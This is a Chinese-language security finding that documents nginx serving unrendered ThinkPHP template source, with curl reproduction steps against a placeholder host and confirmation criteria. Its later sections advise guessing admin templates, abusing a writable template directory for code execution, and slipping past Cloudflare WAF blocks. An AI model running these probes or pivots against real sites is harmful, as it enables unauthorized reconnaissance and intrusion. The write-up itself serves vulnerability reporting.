# ThinkPHP 模板目录静态直出（未解析模板源码泄露）

## 结论
`/assets/template/default/index.html` 被 nginx 当静态文件直接返回，模板引擎未参与解析，
响应体是**模板源码**而不是渲染后的页面：

```html
<!DOCTYPE html>
<html lang="zh">
  <head>
    <meta charset="UTF-8" />
    <meta http-equiv="Cache-Control" content="no-store, no-cache, must-revalidate, max-age=0" />
    <title>{$_website.title??''}</title>
    <meta name="keywords" content="{$_website.keywords??''}" />
    <meta name="description" content="{$_website.description??''}" />
```

## 复现

### 1) 直取模板源文件

```bash
curl -s --noproxy '*' -D - \
  -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36' \
  'https://<TARGET_HOST>/assets/template/default/index.html'
```

实测响应头：

```
HTTP/2 200
content-type: text/html
last-modified: Wed, 05 Nov 2025 10:30:52 GMT
content-length: 1888
```

### 2) 目录索引同样映射到同一份源码

```bash
curl -s --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  'https://<TARGET_HOST>/assets/template/default/'
# 200 1888
```

### 3) 对照组（证明是"只禁目录列表、不禁文件"）

```bash
for p in /assets/ /assets/template/; do
  curl -s --noproxy '*' -o /dev/null -w "$p -> %{http_code} %{size_download}\n" "https://<TARGET_HOST>$p"
done
# /assets/ -> 403 548        （nginx 403 Forbidden）
# /assets/template/ -> 403 548
```

## 判据

| 现象 | 含义 |
|---|---|
| 200 + `text/html` + 含 `{$_website.xxx??''}` | 模板源码直出，成立 |
| 体积 1~2KB 但具备完整页面骨架 | 未渲染模板的典型特征 |
| 上级目录 403、具体文件 200 | nginx 配置遗漏（关 autoindex 未关静态文件） |

## 复用价值

1. 确认后端是 PHP 模板引擎驱动的站点，变量名 `$_website.*` 暴露字段语义（title/keywords/description…）。
2. 给出模板根 `assets/template/<theme>/`，可继续猜 `head.html`、`footer.html`、后台模板 `Public_left.html` 等。
3. 若模板目录可写（另需写点），模板源文件本身是现成的渲染入口。

## 常见失败原因

- **403 + Cloudflare challenge**：未 `--noproxy '*'` 或 UA 不完整，属 WAF 拦截，非不存在。
- **404**：主题名不是 `default`，从首页 CSS/JS 路径反推主题目录名。
- **200 但已是渲染结果**：该目录被 rewrite 到 PHP，换后缀（.htm/.tpl）或换层级再试。